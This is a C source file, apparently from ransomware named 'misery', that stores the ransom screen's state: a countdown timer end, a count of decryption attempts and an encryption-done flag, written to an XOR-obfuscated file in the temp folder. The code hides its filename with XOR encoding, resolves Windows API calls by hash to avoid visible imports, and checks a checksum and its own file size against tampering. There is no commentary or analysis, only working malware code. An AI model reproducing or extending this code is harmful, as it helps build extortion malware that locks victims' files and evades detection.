#include "gui_state.h"
#include "../ncrypt/strenc.h"
#include "../ncrypt/resolver.h"
#include "../misery_config.h"
#include <stdio.h>
#include <string.h>

typedef DWORD (WINAPI *tGetFileAttributesA)(LPCSTR);
typedef BOOL  (WINAPI *tDeleteFileA)(LPCSTR);

/* "msry.dat" XOR-encoded */
static const BYTE st_fname[] = {
    0xCA, 0x48, 0xB0, 0x21, 0x89, 0x5F, 0xA3, 0x2C
};

static DWORD StateChecksum(const MISERY_STATE *s) {
    const BYTE *p = (const BYTE *)s;
    DWORD sum = 0x5A5A5A5A;
    size_t len = offsetof(MISERY_STATE, checksum);
    for (size_t i = 0; i < len; i++)
        sum = (sum << 5) + sum + p[i];
    return sum;
}

static void StateObfuscate(BYTE *data, size_t len) {
    static const BYTE stkey[] = { 0xD3, 0x4F, 0xA1, 0x7C };
    for (size_t i = 0; i < len; i++)
        data[i] ^= stkey[i % sizeof(stkey)];
}

static bool StateGetPath(char *out, size_t outSize) {
    char tempPath[MAX_PATH];
    DWORD len = GetTempPathA(MAX_PATH, tempPath);
    if (len == 0) return false;

    char fname[12];
    SeDec(fname, st_fname, sizeof(st_fname));
    snprintf(out, outSize, "%s%s", tempPath, fname);
    SecureZeroMemory(fname, sizeof(fname));
    return true;
}

static DWORD StateGetExeSize(void) {
    char exePath[MAX_PATH];
    GetModuleFileNameA(NULL, exePath, MAX_PATH);
    FILE *f = fopen(exePath, "rb");
    if (!f) return 0;
    fseek(f, 0, SEEK_END);
    DWORD sz = (DWORD)ftell(f);
    fclose(f);
    return sz;
}

bool StateExists(void) {
    char path[MAX_PATH * 2];
    if (!StateGetPath(path, sizeof(path))) return false;
    tGetFileAttributesA pGetAttr = (tGetFileAttributesA)(void *)
        RslrResolve(H_MOD_KERNEL32, H_FN_GETFILEATTRIBUTESA);
    if (!pGetAttr) return false;
    DWORD attr = pGetAttr(path);
    return (attr != INVALID_FILE_ATTRIBUTES);
}

bool StateSave(ULONGLONG timerEnd, int attempts, DWORD encDone) {
    char path[MAX_PATH * 2];
    if (!StateGetPath(path, sizeof(path))) return false;

    MISERY_STATE state;
    memset(&state, 0, sizeof(state));
    state.magic            = STATE_MAGIC;
    state.version          = STATE_VERSION;
    state.timerEndFileTime = timerEnd;
    state.decryptAttempts  = attempts;
    state.encryptionDone   = encDone;
    state.exeSize          = StateGetExeSize();
    state.checksum         = StateChecksum(&state);

    BYTE buf[sizeof(MISERY_STATE)];
    memcpy(buf, &state, sizeof(state));
    StateObfuscate(buf, sizeof(buf));

    FILE *f = fopen(path, "wb");
    if (!f) return false;
    size_t written = fwrite(buf, 1, sizeof(buf), f);
    fclose(f);

    SecureZeroMemory(&state, sizeof(state));
    SecureZeroMemory(buf, sizeof(buf));

    MiseryLog(MISERY_LOG_INFO, "State saved");
    return (written == sizeof(buf));
}

bool StateLoad(ULONGLONG *timerEnd, int *attempts, DWORD *encDone) {
    char path[MAX_PATH * 2];
    if (!StateGetPath(path, sizeof(path))) return false;

    FILE *f = fopen(path, "rb");
    if (!f) return false;

    BYTE buf[sizeof(MISERY_STATE)];
    size_t rd = fread(buf, 1, sizeof(buf), f);
    fclose(f);

    if (rd != sizeof(buf)) return false;

    StateObfuscate(buf, sizeof(buf));

    MISERY_STATE state;
    memcpy(&state, buf, sizeof(state));
    SecureZeroMemory(buf, sizeof(buf));

    if (state.magic != STATE_MAGIC || state.version != STATE_VERSION) {
        SecureZeroMemory(&state, sizeof(state));
        return false;
    }

    DWORD expected = StateChecksum(&state);
    if (state.checksum != expected) {
        SecureZeroMemory(&state, sizeof(state));
        return false;
    }

    DWORD curSize = StateGetExeSize();
    if (curSize != 0 && state.exeSize != 0 && curSize != state.exeSize) {
        SecureZeroMemory(&state, sizeof(state));
        return false;
    }

    if (timerEnd) *timerEnd = state.timerEndFileTime;
    if (attempts) *attempts = state.decryptAttempts;
    if (encDone)  *encDone  = state.encryptionDone;

    MiseryLog(MISERY_LOG_INFO, "State loaded");
    SecureZeroMemory(&state, sizeof(state));
    return true;
}

void StateDelete(void) {
    char path[MAX_PATH * 2];
    if (!StateGetPath(path, sizeof(path))) return;
    tDeleteFileA pDel = (tDeleteFileA)(void *)
        RslrResolve(H_MOD_KERNEL32, H_FN_DELETEFILEA);
    if (pDel) pDel(path);
}
